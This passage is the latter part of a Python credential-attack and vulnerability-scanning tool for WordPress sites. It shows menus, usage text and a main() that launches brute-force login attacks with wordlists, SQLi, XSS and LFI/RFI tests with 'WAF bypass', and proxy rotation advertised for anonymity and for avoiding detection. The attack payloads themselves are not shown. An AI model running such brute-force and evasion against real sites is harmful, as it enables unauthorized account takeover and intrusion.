                print(f"\n{Fore.YELLOW}Valid Usernames Found:{Style.RESET_ALL}")
                for i, user in enumerate(self.valid_usernames[:20], 1):
                    print(f"  {i:2d}. {user}")
                if len(self.valid_usernames) > 20:
                    print(f"  ... and {len(self.valid_usernames) - 20} more")
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def proxy_config_menu(self):
        """Proxy configuration menu"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🌐 PROXY CONFIGURATION")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Proxy:{Style.RESET_ALL}")
        if self.proxies:
            for protocol, proxy in self.proxies.items():
                print(f"  {protocol}: {proxy}")
        else:
            print(f"  No proxy configured")
        
        if self.proxy_list:
            print(f"\n{Fore.YELLOW}Proxy List:{Style.RESET_ALL}")
            print(f"  {len(self.proxy_list)} proxies loaded")
        
        print(f"\n{Fore.YELLOW}Options:{Style.RESET_ALL}")
        print(f"{Fore.CYAN}1. {Fore.WHITE}Set Single Proxy{Style.RESET_ALL}")
        print(f"{Fore.CYAN}2. {Fore.WHITE}Load Proxy List from File{Style.RESET_ALL}")
        print(f"{Fore.CYAN}3. {Fore.WHITE}Disable Proxy{Style.RESET_ALL}")
        print(f"{Fore.CYAN}4. {Fore.WHITE}Test Proxy Connection{Style.RESET_ALL}")
        print(f"{Fore.CYAN}5. {Fore.WHITE}Back to Main Menu{Style.RESET_ALL}")
        
        choice = input(f"\n{Fore.GREEN}Select option (1-5): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            proxy_url = input(f"{Fore.YELLOW}Enter proxy URL (e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
            if proxy_url:
                self.proxies = {'http': proxy_url, 'https': proxy_url}
                self.session.proxies.update(self.proxies)
                print(f"{Fore.GREEN}[+] Proxy configured: {proxy_url}{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[!] Proxy URL required{Style.RESET_ALL}")
        elif choice == '2':
            proxy_file = input(f"{Fore.YELLOW}Enter proxy list file path: {Style.RESET_ALL}").strip()
            if proxy_file and os.path.exists(proxy_file):
                self.load_proxy_list(proxy_file)
            else:
                print(f"{Fore.RED}[!] File not found: {proxy_file}{Style.RESET_ALL}")
        elif choice == '3':
            self.proxies = None
            self.session.proxies.clear()
            self.proxy_list = []
            print(f"{Fore.YELLOW}[+] Proxy disabled{Style.RESET_ALL}")
        elif choice == '4':
            if self.proxies or self.proxy_list:
                test_url = "http://httpbin.org/ip"
                try:
                    response = self.advanced_request(test_url, timeout=10)
                    if response:
                        print(f"{Fore.GREEN}[+] Proxy connection successful{Style.RESET_ALL}")
                        print(f"{Fore.CYAN}Your IP: {response.json().get('origin', 'Unknown')}{Style.RESET_ALL}")
                    else:
                        print(f"{Fore.RED}[!] Proxy connection failed{Style.RESET_ALL}")
                except Exception as e:
                    print(f"{Fore.RED}[!] Proxy test failed: {str(e)[:50]}{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[!] No proxy configured{Style.RESET_ALL}")
        elif choice == '5':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def load_proxy_list(self, proxy_file):
        """Load proxy list from file"""
        if proxy_file and os.path.exists(proxy_file):
            try:
                with open(proxy_file, 'r', encoding='utf-8') as f:
                    self.proxy_list = [line.strip() for line in f 
                                      if line.strip() and not line.startswith('#')]
                self.print_result("SUCCESS", f"Loaded {len(self.proxy_list)} proxies from {proxy_file}")
            except Exception as e:
                self.print_result("FAILED", f"Error loading proxy list: {str(e)}")
        else:
            self.proxy_list = []

    def rotate_proxy(self):
        """Rotate to next proxy in list"""
        if not self.proxy_list:
            return None
        
        proxy = self.proxy_list[self.current_proxy_index]
        self.current_proxy_index = (self.current_proxy_index + 1) % len(self.proxy_list)
        
        return {
            'http': proxy,
            'https': proxy
        }

    def test_single_credential_menu(self):
        """Test single username/password combination"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"🔐 SINGLE CREDENTIAL TEST")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        username = input(f"{Fore.YELLOW}Enter username: {Style.RESET_ALL}").strip()
        password = input(f"{Fore.YELLOW}Enter password: {Style.RESET_ALL}").strip()
        
        if not username or not password:
            print(f"{Fore.RED}[!] Both username and password are required{Style.RESET_ALL}")
            return
        
        print(f"\n{Fore.CYAN}[*] Testing credentials: {username}:{password}{Style.RESET_ALL}")
        print(f"{Fore.CYAN}[*] Login URL: {self.base_url + self.wp_paths['login']}{Style.RESET_ALL}")
        
        # Use advanced brute force with single mode
        results = self.advanced_brute_force_attack(
            mode="single",
            specific_username=username,
            specific_password=password,
            max_workers=1,
            stop_on_success=True
        )
        
        if not results:
            print(f"\n{Fore.YELLOW}[*] Testing completed. No valid credentials found.{Style.RESET_ALL}")

    def view_results(self):
        """View current scan results"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📊 CURRENT SCAN RESULTS")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Scan Information:{Style.RESET_ALL}")
        print(f"  Target: {self.base_url}")
        print(f"  Tests Completed: {self.stats['total_tests']}")
        print(f"  Security Score: {self.results.get('security_score', 0)}%")
        print(f"  Security Grade: {self.results.get('security_grade', 'N/A')}")
        
        print(f"\n{Fore.YELLOW}Statistics:{Style.RESET_ALL}")
        print(f"  {Fore.GREEN}✓ Passed: {self.stats['passed']}{Style.RESET_ALL}")
        print(f"  {Fore.YELLOW}⚠ Warnings: {self.stats['warnings']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}✗ Failed: {self.stats['failed']}{Style.RESET_ALL}")
        print(f"  {Fore.RED}🔥 Critical: {self.stats['critical']}{Style.RESET_ALL}")
        
        # Critical Issues
        if self.results["critical_issues"]:
            print(f"\n{Fore.RED}🚨 CRITICAL ISSUES:{Style.RESET_ALL}")
            for i, issue in enumerate(self.results["critical_issues"][:5], 1):
                print(f"  {Fore.RED}{i}. {issue['issue']}{Style.RESET_ALL}")
                if issue['url']:
                    print(f"     {Fore.CYAN}URL: {issue['url'][:70]}...{Style.RESET_ALL}")
            if len(self.results["critical_issues"]) > 5:
                print(f"  {Fore.YELLOW}... and {len(self.results['critical_issues']) - 5} more{Style.RESET_ALL}")
        
        # Brute Force Results
        if self.results["brute_force_results"]["attempts"] > 0:
            print(f"\n{Fore.YELLOW}🔑 Brute Force Results:{Style.RESET_ALL}")
            print(f"  Attempts: {self.results['brute_force_results']['attempts']}")
            print(f"  Failed Logins: {self.results['brute_force_results']['failed_logins']}")
            
            if self.results["brute_force_results"]["successful_logins"]:
                print(f"  {Fore.RED}Successful Logins: {len(self.results['brute_force_results']['successful_logins'])}{Style.RESET_ALL}")
                for i, cred in enumerate(self.results["brute_force_results"]["successful_logins"][:3], 1):
                    print(f"    {Fore.RED}{i}. {cred}{Style.RESET_ALL}")
                if len(self.results["brute_force_results"]["successful_logins"]) > 3:
                    print(f"    {Fore.YELLOW}... and {len(self.results['brute_force_results']['successful_logins']) - 3} more{Style.RESET_ALL}")
            else:
                print(f"  {Fore.GREEN}No valid credentials found{Style.RESET_ALL}")
            
            if self.results["brute_force_results"]["valid_usernames_found"]:
                print(f"  {Fore.YELLOW}Valid Usernames Found: {len(self.results['brute_force_results']['valid_usernames_found'])}{Style.RESET_ALL}")
                for i, username in enumerate(self.results["brute_force_results"]["valid_usernames_found"][:3], 1):
                    print(f"    {Fore.YELLOW}{i}. {username}{Style.RESET_ALL}")
                if len(self.results["brute_force_results"]["valid_usernames_found"]) > 3:
                    print(f"    {Fore.YELLOW}... and {len(self.results['brute_force_results']['valid_usernames_found']) - 3} more{Style.RESET_ALL}")
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...{Style.RESET_ALL}")

    def scan_settings_menu(self):
        """Configure scan settings"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"⚙️ SCAN SETTINGS")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Request Delay: {self.delay}s")
        print(f"  2. Timeout: {self.timeout}s")
        print(f"  3. User Agent: {self.user_agent[:50]}...")
        print(f"  4. Max Workers (Brute Force): 10")
        print(f"  5. WAF Bypass: Enabled")
        print(f"  6. Retry Count: 3")
        print(f"  7. Back to Main Menu")
        
        choice = input(f"\n{Fore.GREEN}Select setting to configure (1-7): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            try:
                delay = float(input(f"{Fore.YELLOW}Enter delay in seconds (0-10): {Style.RESET_ALL}"))
                if 0 <= delay <= 10:
                    self.delay = delay
                    print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 0 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '2':
            try:
                timeout = int(input(f"{Fore.YELLOW}Enter timeout in seconds (1-60): {Style.RESET_ALL}"))
                if 1 <= timeout <= 60:
                    self.timeout = timeout
                    print(f"{Fore.GREEN}[+] Timeout set to: {timeout}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 60{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '3':
            user_agent = input(f"{Fore.YELLOW}Enter custom User-Agent (or Enter for random): {Style.RESET_ALL}").strip()
            if user_agent:
                self.user_agent = user_agent
                self.session.headers.update({'User-Agent': user_agent})
                print(f"{Fore.GREEN}[+] User-Agent updated{Style.RESET_ALL}")
            else:
                self.user_agent = self.get_advanced_user_agent()
                self.session.headers.update({'User-Agent': self.user_agent})
                print(f"{Fore.GREEN}[+] Random User-Agent selected{Style.RESET_ALL}")
        elif choice == '4':
            try:
                workers = int(input(f"{Fore.YELLOW}Enter max workers (1-50): {Style.RESET_ALL}"))
                if 1 <= workers <= 50:
                    print(f"{Fore.GREEN}[+] Max workers set to: {workers}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 50{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '5':
            waf_bypass = input(f"{Fore.YELLOW}Enable WAF bypass techniques? (y/n): {Style.RESET_ALL}").lower()
            if waf_bypass in ['y', 'yes']:
                print(f"{Fore.GREEN}[+] WAF bypass enabled{Style.RESET_ALL}")
            else:
                print(f"{Fore.YELLOW}[+] WAF bypass disabled{Style.RESET_ALL}")
        elif choice == '6':
            try:
                retry = int(input(f"{Fore.YELLOW}Enter retry count (1-10): {Style.RESET_ALL}"))
                if 1 <= retry <= 10:
                    print(f"{Fore.GREEN}[+] Retry count set to: {retry}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '7':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

    def show_all_commands(self):
        """Display all available commands with detailed examples"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📖 ALL COMMANDS & EXAMPLES")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        commands = {
            "Basic Usage": [
                {
                    "command": "python3 wp_security_tester.py --url https://example.com",
                    "description": "Interactive mode with target URL",
                    "example": "python3 wp_security_tester.py --url https://target-site.com",
                    "notes": "Launches interactive menu for the target"
                }
            ],
            "Comprehensive Scans": [
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --full",
                    "description": "Run complete security assessment",
                    "example": "python3 wp_security_tester.py --url https://wordpress-site.com --full",
                    "notes": "Includes: WordPress detection, login security, username enumeration, SQLi, XSS, LFI/RFI tests"
                }
            ],
            "Brute Force Attacks": [
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --brute",
                    "description": "Full brute force attack (username list + password list)",
                    "example": "python3 wp_security_tester.py --url https://target.com --brute",
                    "notes": "Tests all username/password combinations from default wordlists"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --brute --username admin",
                    "description": "Password list attack on specific username",
                    "example": "python3 wp_security_tester.py --url https://target.com --brute --username admin",
                    "notes": "Tests password list against 'admin' username"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --brute --password admin123",
                    "description": "Username list attack with specific password",
                    "example": "python3 wp_security_tester.py --url https://target.com --brute --password P@ssw0rd123",
                    "notes": "Tests username list with password 'admin123'"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --brute --username admin --password admin123",
                    "description": "Single credential test",
                    "example": "python3 wp_security_tester.py --url https://target.com --brute --username admin --password P@ssw0rd!",
                    "notes": "Tests single username/password combination"
                }
            ],
            "Vulnerability Testing": [
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --vuln sql",
                    "description": "SQL Injection testing",
                    "example": "python3 wp_security_tester.py --url https://target.com --vuln sql",
                    "notes": "Tests for SQL injection vulnerabilities with WAF bypass techniques"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --vuln xss",
                    "description": "Cross-Site Scripting testing",
                    "example": "python3 wp_security_tester.py --url https://target.com --vuln xss",
                    "notes": "Tests for XSS vulnerabilities in different contexts"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --vuln lfi",
                    "description": "Local File Inclusion testing",
                    "example": "python3 wp_security_tester.py --url https://target.com --vuln lfi",
                    "notes": "Tests for LFI vulnerabilities with path traversal techniques"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --vuln rfi",
                    "description": "Remote File Inclusion testing",
                    "example": "python3 wp_security_tester.py --url https://target.com --vuln rfi",
                    "notes": "Tests for RFI vulnerabilities"
                }
            ],
            "Advanced Options": [
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --userlist users.txt --passlist passwords.txt",
                    "description": "Use custom wordlists",
                    "example": "python3 wp_security_tester.py --url https://target.com --userlist custom_users.txt --passlist rockyou.txt",
                    "notes": "Load custom username and password lists"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --proxy http://127.0.0.1:8080",
                    "description": "Use proxy for requests",
                    "example": "python3 wp_security_tester.py --url https://target.com --proxy http://localhost:8080",
                    "notes": "Route all requests through specified proxy"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --proxylist proxies.txt",
                    "description": "Use proxy list from file",
                    "example": "python3 wp_security_tester.py --url https://target.com --proxylist proxy_list.txt",
                    "notes": "Rotate through multiple proxies from file"
                },
                {
                    "command": "python3 wp_security_tester.py --url https://example.com --delay 1 --workers 20",
                    "description": "Configure request delay and workers",
                    "example": "python3 wp_security_tester.py --url https://target.com --delay 0.5 --workers 15",
                    "notes": "Set delay between requests (seconds) and number of concurrent workers"
                }
            ],
            "Interactive Mode Options": [
                {
                    "command": "Option 1",
                    "description": "Run Comprehensive Security Scan",
                    "notes": "Complete security assessment including all tests"
                },
                {
                    "command": "Option 2",
                    "description": "Advanced Brute Force Attack",
                    "notes": "Intelligent brute force with username enumeration"
                },
                {
                    "command": "Option 3",
                    "description": "Test Specific Vulnerability",
                    "notes": "Choose from SQLi, XSS, LFI/RFI tests"
                },
                {
                    "command": "Option 4",
                    "description": "Username Enumeration Test",
                    "notes": "Discover valid usernames through various techniques"
                },
                {
                    "command": "Option 5",
                    "description": "Load Custom Wordlists",
                    "notes": "Manage username and password wordlists"
                },
                {
                    "command": "Option 6",
                    "description": "Configure Proxy Settings",
                    "notes": "Setup proxy for anonymous testing"
                },
                {
                    "command": "Option 7",
                    "description": "View Current Results",
                    "notes": "Display scan results and statistics"
                },
                {
                    "command": "Option 8",
                    "description": "Generate Report",
                    "notes": "Create detailed text report"
                },
                {
                    "command": "Option 9",
                    "description": "Test Single Credential",
                    "notes": "Test specific username/password combination"
                },
                {
                    "command": "Option 10",
                    "description": "Scan Settings",
                    "notes": "Configure tool parameters"
                },
                {
                    "command": "Option 11",
                    "description": "Show All Commands (this menu)",
                    "notes": "Display all available commands with examples"
                },
                {
                    "command": "Option 0",
                    "description": "Exit",
                    "notes": "Exit the tool"
                }
            ]
        }
        
        for category, cmd_list in commands.items():
            print(f"\n{Fore.YELLOW}{category}:{Style.RESET_ALL}")
            print(f"{Fore.CYAN}{'-'*60}{Style.RESET_ALL}")
            
            for cmd in cmd_list:
                print(f"\n{Fore.GREEN}Command:{Style.RESET_ALL} {cmd['command']}")
                print(f"{Fore.CYAN}Description:{Style.RESET_ALL} {cmd['description']}")
                
                if 'example' in cmd:
                    print(f"{Fore.YELLOW}Example:{Style.RESET_ALL} {cmd['example']}")
                
                print(f"{Fore.WHITE}Notes:{Style.RESET_ALL} {cmd['notes']}")
        
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"📝 TESTING EXAMPLES BY CATEGORY:")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        examples = [
            {
                "scenario": "Complete security assessment of a WordPress site",
                "command": "python3 wp_security_tester.py --url https://wordpress-site.com --full",
                "expected_output": "Comprehensive report with all vulnerabilities found"
            },
            {
                "scenario": "Brute force attack with custom wordlists",
                "command": "python3 wp_security_tester.py --url https://target.com --brute --userlist users.txt --passlist passwords.txt --delay 0.3 --workers 20",
                "expected_output": "List of valid credentials and discovered usernames"
            },
            {
                "scenario": "SQL injection testing only",
                "command": "python3 wp_security_tester.py --url https://target.com --vuln sql",
                "expected_output": "SQL injection vulnerabilities report"
            },
            {
                "scenario": "Multiple vulnerability tests",
                "command": "python3 wp_security_tester.py --url https://target.com --vuln sql --vuln xss --vuln lfi",
                "expected_output": "Combined report for multiple vulnerability types"
            },
            {
                "scenario": "Anonymous testing through proxy",
                "command": "python3 wp_security_tester.py --url https://target.com --full --proxy http://127.0.0.1:8080 --delay 1",
                "expected_output": "Complete assessment through proxy with rate limiting"
            }
        ]
        
        for i, example in enumerate(examples, 1):
            print(f"\n{Fore.YELLOW}{i}. {example['scenario']}{Style.RESET_ALL}")
            print(f"{Fore.GREEN}Command:{Style.RESET_ALL} {example['command']}")
            print(f"{Fore.CYAN}Expected Output:{Style.RESET_ALL} {example['expected_output']}")
        
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"⚠️ IMPORTANT NOTES:")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        notes = [
            "1. Always obtain proper authorization before testing",
            "2. Use --delay to avoid rate limiting and detection",
            "3. Custom wordlists significantly improve success rates",
            "4. Reports are saved in 'wp_security_results/' directory",
            "5. Found credentials are saved in 'found_data/' subdirectory",
            "6. Use proxies for anonymity in penetration testing",
            "7. All modes can be combined (--full --brute --vuln sql, etc.)",
            "8. Interactive mode provides the most control and options",
            "9. The tool includes advanced WAF bypass techniques",
            "10. Always follow responsible disclosure practices"
        ]
        
        for note in notes:
            print(f"{Fore.WHITE}• {note}{Style.RESET_ALL}")
        
        print(f"\n{Fore.GREEN}[*] Quick Start Guide:{Style.RESET_ALL}")
        print(f"   1. python3 wp_security_tester.py --url https://target.com --full")
        print(f"   2. Review the generated report")
        print(f"   3. python3 wp_security_tester.py --url https://target.com --brute")
        print(f"   4. Test specific vulnerabilities as needed")
        
        input(f"\n{Fore.YELLOW}Press Enter to continue...{Style.RESET_ALL}")

    def configure_attack_parameters(self):
        """Configure brute force attack parameters"""
        print(f"\n{Fore.CYAN}{'='*80}")
        print(f"⚙️ ATTACK PARAMETERS CONFIGURATION")
        print(f"{'='*80}{Style.RESET_ALL}")
        
        print(f"\n{Fore.YELLOW}Current Settings:{Style.RESET_ALL}")
        print(f"  1. Max Workers: 10")
        print(f"  2. Request Delay: {self.delay}s")
        print(f"  3. Max Attempts: Unlimited")
        print(f"  4. Stop on Success: Yes")
        print(f"  5. Use Proxies: {'Yes' if self.proxy_list else 'No'}")
        print(f"  6. Back to Brute Force Menu")
        
        choice = input(f"\n{Fore.GREEN}Select parameter to configure (1-6): {Style.RESET_ALL}").strip()
        
        if choice == '1':
            try:
                workers = int(input(f"{Fore.YELLOW}Enter number of workers (1-50): {Style.RESET_ALL}"))
                if 1 <= workers <= 50:
                    print(f"{Fore.GREEN}[+] Workers set to: {workers}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 1 and 50{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '2':
            try:
                delay = float(input(f"{Fore.YELLOW}Enter delay in seconds (0-10): {Style.RESET_ALL}"))
                if 0 <= delay <= 10:
                    self.delay = delay
                    print(f"{Fore.GREEN}[+] Delay set to: {delay}s{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Must be between 0 and 10{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '3':
            try:
                attempts = int(input(f"{Fore.YELLOW}Enter max attempts (0 for unlimited): {Style.RESET_ALL}"))
                if attempts >= 0:
                    print(f"{Fore.GREEN}[+] Max attempts set to: {attempts}{Style.RESET_ALL}")
                else:
                    print(f"{Fore.RED}[!] Invalid number{Style.RESET_ALL}")
            except:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '4':
            stop = input(f"{Fore.YELLOW}Stop on first success? (y/n): {Style.RESET_ALL}").lower()
            if stop in ['y', 'yes']:
                print(f"{Fore.GREEN}[+] Will stop on first success{Style.RESET_ALL}")
            elif stop in ['n', 'no']:
                print(f"{Fore.YELLOW}[+] Will continue after first success{Style.RESET_ALL}")
            else:
                print(f"{Fore.RED}[!] Invalid input{Style.RESET_ALL}")
        elif choice == '5':
            proxy_file = input(f"{Fore.YELLOW}Enter proxy list file path (or Enter to disable): {Style.RESET_ALL}").strip()
            if proxy_file:
                self.load_proxy_list(proxy_file)
            else:
                self.proxy_list = []
                print(f"{Fore.YELLOW}[+] Proxies disabled{Style.RESET_ALL}")
        elif choice == '6':
            return
        else:
            print(f"{Fore.RED}[!] Invalid option{Style.RESET_ALL}")

def print_usage():
    """Print usage instructions"""
    print(f"""
{Fore.CYAN}WordPress Ultimate Security Tester v5.0 - Usage{Style.RESET_ALL}

{Fore.YELLOW}Basic Usage:{Style.RESET_ALL}
  python3 wp_security_tester.py --url https://example.com

{Fore.YELLOW}Advanced Options:{Style.RESET_ALL}
  --url URL              Target WordPress site URL (required)
  --proxy PROXY          Use proxy (e.g., http://127.0.0.1:8080)
  --userlist FILE        Custom username wordlist
  --passlist FILE        Custom password wordlist
  --proxylist FILE       Proxy list file
  --delay SECONDS        Delay between requests (default: 0.5)
  --workers NUM          Number of concurrent workers (default: 10)
  --username USER        Specific username for brute force
  --password PASS        Specific password for brute force
  --full                 Run full comprehensive scan
  --brute                Run brute force attack only
  --vuln TYPE            Test specific vulnerability (can use multiple times)
  --help                 Show this help message

{Fore.YELLOW}Brute Force Modes:{Style.RESET_ALL}
  Mode 1: Full attack (Username List + Password List)
    python3 wp_security_tester.py --url https://example.com --brute
  
  Mode 2: Username list + Specific password
    python3 wp_security_tester.py --url https://example.com --brute --password admin123
  
  Mode 3: Specific username + Password list
    python3 wp_security_tester.py --url https://example.com --brute --username admin
  
  Mode 4: Single credential test
    python3 wp_security_tester.py --url https://example.com --brute --username admin --password admin123

{Fore.YELLOW}Vulnerability Types:{Style.RESET_ALL}
  sql       - SQL Injection (with WAF bypass techniques)
  xss       - Cross-Site Scripting (multiple contexts)
  lfi       - Local File Inclusion (path traversal)
  rfi       - Remote File Inclusion

{Fore.YELLOW}Examples:{Style.RESET_ALL}
  # Complete security assessment
  python3 wp_security_tester.py --url https://wordpress-site.com --full
  
  # Brute force with custom wordlists
  python3 wp_security_tester.py --url https://target.com --brute --userlist users.txt --passlist passwords.txt
  
  # Test multiple vulnerabilities
  python3 wp_security_tester.py --url https://target.com --vuln sql --vuln xss --vuln lfi
  
  # Anonymous testing through proxy
  python3 wp_security_tester.py --url https://target.com --full --proxy http://127.0.0.1:8080 --delay 1
  
  # Single credential test
  python3 wp_security_tester.py --url https://target.com --brute --username admin --password P@ssw0rd!
  
  # All tests combined
  python3 wp_security_tester.py --url https://target.com --full --brute --vuln sql --vuln xss

{Fore.YELLOW}Interactive Mode:{Style.RESET_ALL}
  python3 wp_security_tester.py
    """)

def main():
    """Main entry point"""
    import argparse
    
    parser = argparse.ArgumentParser(description='WordPress Ultimate Security Tester v5.0', add_help=False)
    parser.add_argument('--url', help='Target WordPress URL')
    parser.add_argument('--proxy', help='Proxy URL')
    parser.add_argument('--userlist', help='Username wordlist file')
    parser.add_argument('--passlist', help='Password wordlist file')
    parser.add_argument('--proxylist', help='Proxy list file')
    parser.add_argument('--delay', type=float, default=0.5, help='Delay between requests')
    parser.add_argument('--workers', type=int, default=10, help='Number of workers')
    parser.add_argument('--username', help='Specific username for brute force')
    parser.add_argument('--password', help='Specific password for brute force')
    parser.add_argument('--full', action='store_true', help='Run full scan')
    parser.add_argument('--brute', action='store_true', help='Run brute force only')
    parser.add_argument('--vuln', help='Test specific vulnerability (can be used multiple times)', action='append')
    parser.add_argument('--help', action='store_true', help='Show help')
    
    try:
        args = parser.parse_args()
    except:
        print_usage()
        return
    
    if args.help or len(sys.argv) == 1:
        print_usage()
        
        if len(sys.argv) == 1:
            # Interactive mode
            print(f"\n{Fore.CYAN}Starting interactive mode...{Style.RESET_ALL}")
            url = input(f"{Fore.YELLOW}Enter WordPress site URL: {Style.RESET_ALL}").strip()
            if not url:
                print(f"{Fore.RED}[!] URL is required{Style.RESET_ALL}")
                return
            
            if not url.startswith(('http://', 'https://')):
                url = 'http://' + url
            
            proxy = input(f"{Fore.YELLOW}Proxy URL (optional, e.g., http://127.0.0.1:8080): {Style.RESET_ALL}").strip()
            proxies = {'http': proxy, 'https': proxy} if proxy else None
            
            tester = WordPressSecurityTester(base_url=url, proxies=proxies)
            tester.interactive_menu()
        return
    
    if not args.url:
        print(f"{Fore.RED}[!] URL is required. Use --url option.{Style.RESET_ALL}")
        print_usage()
        return
    
    # Configure tester
    proxies = None
    if args.proxy:
        proxies = {'http': args.proxy, 'https': args.proxy}
    
    tester = WordPressSecurityTester(
        base_url=args.url,
        proxies=proxies,
        delay=args.delay
    )
    
    # Load custom wordlists if provided
    if args.userlist:
        tester.load_wordlists(username_file=args.userlist)
    if args.passlist:
        tester.load_wordlists(password_file=args.passlist)
    if args.proxylist:
        tester.load_proxy_list(args.proxylist)
    
    # Run requested tests
    if args.full:
        tester.run_comprehensive_scan()
    
    if args.brute:
        # Determine brute force mode based on provided parameters
        if args.username and args.password:
            # Single credential test
            tester.advanced_brute_force_attack(mode="single", 
                                             specific_username=args.username,
                                             specific_password=args.password,
                                             max_workers=args.workers)
        elif args.username:
            # Specific username + password list
            tester.advanced_brute_force_attack(mode="password_only",
                                             specific_username=args.username,
                                             max_workers=args.workers)
        elif args.password:
            # Username list + specific password
            tester.advanced_brute_force_attack(mode="username_only",
                                             specific_password=args.password,
                                             max_workers=args.workers)
        else:
            # Full attack (username list + password list)
            tester.advanced_brute_force_attack(mode="both",
                                             max_workers=args.workers)
    
    if args.vuln:
        vulnerability_tests = {
            'sql': tester.advanced_sql_injection_test,
            'xss': tester.advanced_xss_test,
            'lfi': tester.advanced_file_inclusion_test,
            'rfi': tester.advanced_file_inclusion_test,
        }
        
        for vuln_type in args.vuln:
            if vuln_type in vulnerability_tests:
                vulnerability_tests[vuln_type]()
            else:
                print(f"{Fore.RED}[!] Unknown vulnerability type: {vuln_type}{Style.RESET_ALL}")
                print(f"{Fore.YELLOW}Available types: {', '.join(vulnerability_tests.keys())}{Style.RESET_ALL}")
    
    # If no specific tests requested, run interactive mode
    if not (args.full or args.brute or args.vuln):
        tester.interactive_menu()

if __name__ == "__main__":
    try:
        main()
    except KeyboardInterrupt:
        print(f"\n\n{Fore.YELLOW}[!] Scan interrupted by user{Style.RESET_ALL}")
        sys.exit(0)
    except Exception as e:
        print(f"\n{Fore.RED}[!] Fatal error: {str(e)}{Style.RESET_ALL}")
        import traceback
        traceback.print_exc()
        sys.exit(1)